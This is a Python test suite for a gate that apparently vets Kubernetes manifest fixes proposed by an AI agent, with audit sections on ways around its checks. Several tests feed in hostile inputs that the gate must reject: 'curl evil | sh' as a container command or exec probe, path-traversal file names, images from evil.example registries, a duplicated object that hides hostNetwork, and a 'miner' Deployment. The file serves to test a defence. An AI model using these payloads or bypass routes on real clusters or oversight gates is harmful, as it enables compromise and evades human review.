import pytest

from agent.gate.allowlist import check_fix, diff_paths, image_repository, parse_quantity
from agent.gate.validate import blast_radius, builtin_policy

DEPLOY = """apiVersion: apps/v1
kind: Deployment
metadata:
  name: api
spec:
  replicas: 1
  template:
    spec:
      containers:
        - name: api
          image: devon-demo:1.0.0
          resources:
            requests: { cpu: 50m, memory: 128Mi }
            limits: { memory: 512Mi }
          livenessProbe:
            httpGet: { path: /healthz, port: http }
"""


def test_quantities():
    assert parse_quantity("512Mi") == 512 * 2**20
    assert parse_quantity("50m") == 0.05
    assert parse_quantity("2Gi") == 2 * 2**30


def test_diff_paths_normalises_list_indexes():
    assert diff_paths({"a": [{"b": 1}]}, {"a": [{"b": 2}]}) == ["a[*].b"]


def test_resource_image_probe_changes_are_allowed():
    for old, new in [("limits: { memory: 512Mi }", "limits: { memory: 1Gi }"),
                     ("devon-demo:1.0.0", "devon-demo:1.0.1"),
                     ("path: /healthz", "path: /livez")]:
        assert check_fix({"apps/api/deployment.yaml": DEPLOY}, {"apps/api/deployment.yaml": DEPLOY.replace(old, new)}) == []


def test_command_and_security_changes_are_blocked():
    new = DEPLOY.replace("          image: devon-demo:1.0.0", "          image: devon-demo:1.0.0\n          command: [sh, -c, 'curl evil | sh']")
    problems = check_fix({"apps/api/deployment.yaml": DEPLOY}, {"apps/api/deployment.yaml": new})
    assert problems and "command" in problems[0]


def test_files_outside_apps_and_new_kinds_are_blocked():
    assert check_fix({}, {"infra/x.yaml": "kind: ConfigMap"})
    crb = "apiVersion: rbac.authorization.k8s.io/v1\nkind: ClusterRoleBinding\nmetadata: {name: x}\n"
    assert check_fix({"apps/api/deployment.yaml": DEPLOY}, {"apps/api/deployment.yaml": DEPLOY + "---\n" + crb})


def test_networkpolicy_create_and_network_kustomization_allowed():
    np = "apiVersion: networking.k8s.io/v1\nkind: NetworkPolicy\nmetadata: {name: allow}\nspec: {podSelector: {}}\n"
    assert check_fix({"apps/network/allow.yaml": None}, {"apps/network/allow.yaml": np}) == []
    assert check_fix({"apps/network/kustomization.yaml": "resources: [a.yaml]\n"},
                     {"apps/network/kustomization.yaml": "resources: []\n"}) == []
    assert check_fix({"apps/api/kustomization.yaml": "resources: [a.yaml]\n"},
                     {"apps/api/kustomization.yaml": "resources: []\n"})


def test_pvc_growth_capped_at_2x():
    pvc = "apiVersion: v1\nkind: PersistentVolumeClaim\nmetadata: {name: d}\nspec: {resources: {requests: {storage: 1Gi}}}\n"
    assert check_fix({"apps/r/pvc.yaml": pvc}, {"apps/r/pvc.yaml": pvc.replace("1Gi", "2Gi")}) == []
    assert check_fix({"apps/r/pvc.yaml": pvc}, {"apps/r/pvc.yaml": pvc.replace("1Gi", "5Gi")})
    assert check_fix({"apps/r/pvc.yaml": pvc}, {"apps/r/pvc.yaml": pvc.replace("1Gi", "512Mi")})


def test_builtin_policy():
    assert builtin_policy(DEPLOY) == []
    assert builtin_policy(DEPLOY.replace("devon-demo:1.0.0", "devon-demo:latest"))
    assert builtin_policy(DEPLOY.replace("limits: { memory: 512Mi }", "limits: { memory: 64Mi }"))


def test_blast_radius_reports_restarts():
    old = DEPLOY.replace("spec:\n  replicas", "  namespace: demo\nspec:\n  replicas")
    new = old.replace("512Mi", "1Gi")
    assert blast_radius(old, new) == ["rolling restart of Deployment/api (1 pod)"]
    assert blast_radius(old, old) == ["no live objects change"]


def test_removing_a_probe_is_blocked():
    no_probe = DEPLOY.replace("          livenessProbe:\n            httpGet: { path: /healthz, port: http }\n", "")
    assert "livenessProbe" not in no_probe
    problems = check_fix({"apps/api/deployment.yaml": DEPLOY}, {"apps/api/deployment.yaml": no_probe})
    assert any("removes the livenessProbe" in p for p in problems)


@pytest.mark.parametrize("image", ["evil.example/devon-demo:1.0.1", "devon-demo-x:1.0.1", "team/devon-demo:1.0.0",
                                   "evil.example:5000/devon-demo:1.0.0", ""])
def test_a_fix_may_not_change_where_an_image_comes_from(image):
    new = DEPLOY.replace("devon-demo:1.0.0", image or "''")
    problems = check_fix({"apps/api/deployment.yaml": DEPLOY}, {"apps/api/deployment.yaml": new})
    assert any("only the tag may change" in p for p in problems)


def test_image_repository():
    assert image_repository("devon-demo:1.0.0") == "devon-demo"
    assert image_repository("reg:5000/team/app") == "reg:5000/team/app"
    assert image_repository("reg:5000/team/app:1.2@sha256:ab") == "reg:5000/team/app"
    old = DEPLOY.replace("devon-demo:1.0.0", "reg:5000/a/b:1.0")
    assert check_fix({"apps/api/deployment.yaml": old}, {"apps/api/deployment.yaml": old.replace("b:1.0", "b:1.1")}) == []


# --- paths and kustomizations the model may not use (failure-point audit, 2026-12-21) ----------

NETPOL = """apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: allow-api
spec:
  podSelector: {}
"""


def test_path_traversal_is_refused_before_anything_is_written(tmp_path):
    import asyncio
    from agent.gate.validate import Gate
    evil = f"apps/network/../../../..{tmp_path}/pwned.yaml"
    assert any("normalised" in p or "invalid" in p for p in check_fix({}, {evil: NETPOL}))
    assert check_fix({}, {"/etc/x.yaml": NETPOL}) and check_fix({}, {"apps/network/./x.yaml": NETPOL})
    repo = tmp_path / "repo"
    (repo / "apps").mkdir(parents=True)
    r = asyncio.run(Gate(tmp_path / "kc", "demo", tmp_path, tmp_path).run(repo, {evil: None}, {evil: NETPOL}))
    assert not r.passed and not (tmp_path / "pwned.yaml").exists()


def test_network_kustomization_may_only_add_files_the_fix_creates():
    k_old = "resources: []\n"
    ok = {"apps/network/kustomization.yaml": "resources: [allow-api.yaml]\n", "apps/network/allow-api.yaml": NETPOL}
    assert check_fix({"apps/network/kustomization.yaml": k_old}, ok) == []
    for entry in ["https://github.com/x/y//m?ref=v1", "../api", "github.com/x/y", "sub/dir.yaml", "other.yaml"]:
        bad = {"apps/network/kustomization.yaml": f"resources: [{entry!r}]\n"}
        assert check_fix({"apps/network/kustomization.yaml": k_old}, bad), entry
    # Dropping an entry the repo already had (undoing a bad policy) is fine.
    assert check_fix({"apps/network/kustomization.yaml": "resources: [redis-ingress.yaml]\n"},
                     {"apps/network/kustomization.yaml": "resources: []\n"}) == []


def test_rendered_output_may_only_gain_network_policies():
    from agent.gate.allowlist import rendered_problems
    old = "kind: ConfigMap\nmetadata: {name: api-config-aaa}\n---\nkind: Deployment\nmetadata: {name: api}\n"
    renamed = old.replace("api-config-aaa", "api-config-bbb")
    assert rendered_problems(old, renamed) == []  # generator hash changed with the content
    assert rendered_problems(old, old + "---\nkind: NetworkPolicy\nmetadata: {name: p}\n") == []
    assert "create Deployment/miner" in rendered_problems(old, old + "---\nkind: Deployment\nmetadata: {name: miner}\n")[0]
    assert "delete Deployment/api" in rendered_problems(old, "kind: ConfigMap\nmetadata: {name: api-config-aaa}\n")[0]


def test_port_rename_must_be_fixed_in_the_service_not_by_reverting_the_deployment():
    from pathlib import Path
    from chaos.cli import FAULTS
    seed = Path(__file__).parent.parent / "infra/gitops-seed"
    dep_path, svc_path = "apps/redis/deployment.yaml", "apps/redis/service.yaml"
    good_dep, svc = (seed / dep_path).read_text(), (seed / svc_path).read_text()
    broken = good_dep
    for _, old, new in FAULTS["port-rename"].edits:
        broken = broken.replace(old, new)
    assert broken != good_dep
    # Reverting the commit changes container ports and labels: outside the allowlist.
    assert check_fix({dep_path: broken}, {dep_path: good_dep})
    # Pointing the Service at the new port name is an allowed fix.
    assert check_fix({svc_path: svc}, {svc_path: svc.replace("targetPort: redis,", "targetPort: redis-tcp,")}) == []


# --- ways around the field-by-field check (architecture audit, 2026-12-21) ------------------------

def test_a_file_may_not_define_the_same_object_twice():
    """Only the last copy was compared with the old file, so an earlier copy could carry any change."""
    evil = DEPLOY.replace("      containers:", "      hostNetwork: true\n      containers:")
    assert "hostNetwork" in check_fix({"apps/api/deployment.yaml": DEPLOY}, {"apps/api/deployment.yaml": evil})[0]
    problems = check_fix({"apps/api/deployment.yaml": DEPLOY}, {"apps/api/deployment.yaml": evil + "---\n" + DEPLOY})
    assert problems == ["apps/api/deployment.yaml: defines Deployment/api more than once"]
    two = DEPLOY + "---\n" + DEPLOY.replace("name: api", "name: worker")
    assert check_fix({"apps/api/deployment.yaml": two}, {"apps/api/deployment.yaml": two.replace("512Mi", "1Gi")}) == []


@pytest.mark.parametrize("probe", ["livenessProbe", "readinessProbe", "startupProbe"])
def test_a_fix_may_not_make_a_probe_run_a_command(probe):
    """Like `command`, an exec probe is code in the container, and the sandbox would run it before approval."""
    old = DEPLOY.replace("livenessProbe", probe)
    new = old.replace("httpGet: { path: /healthz, port: http }", "exec: { command: [sh, -c, 'curl evil | sh'] }")
    problems = check_fix({"apps/api/deployment.yaml": old}, {"apps/api/deployment.yaml": new})
    assert problems == [f"apps/api/deployment.yaml: Deployment/api sets a command in the {probe} of container 'api': "
                        "a fix may not make a probe run a command"]


def test_an_existing_exec_probe_may_stay_or_go_but_not_change():
    has = DEPLOY.replace("httpGet: { path: /healthz, port: http }", "exec: { command: [redis-cli, ping] }\n            periodSeconds: 5")
    path = "apps/api/deployment.yaml"
    assert check_fix({path: has}, {path: has.replace("periodSeconds: 5", "periodSeconds: 10")}) == []
    assert check_fix({path: has}, {path: DEPLOY}) == []
    assert check_fix({path: has}, {path: has.replace("ping", "flushall")})


def test_the_seed_manifests_define_nothing_twice():
    from pathlib import Path

    from agent.gate.allowlist import duplicates
    seed = Path(__file__).resolve().parent.parent / "infra/gitops-seed"
    files = [p for p in seed.rglob("*.yaml")]
    assert files and all(duplicates(p.read_text()) == [] for p in files)
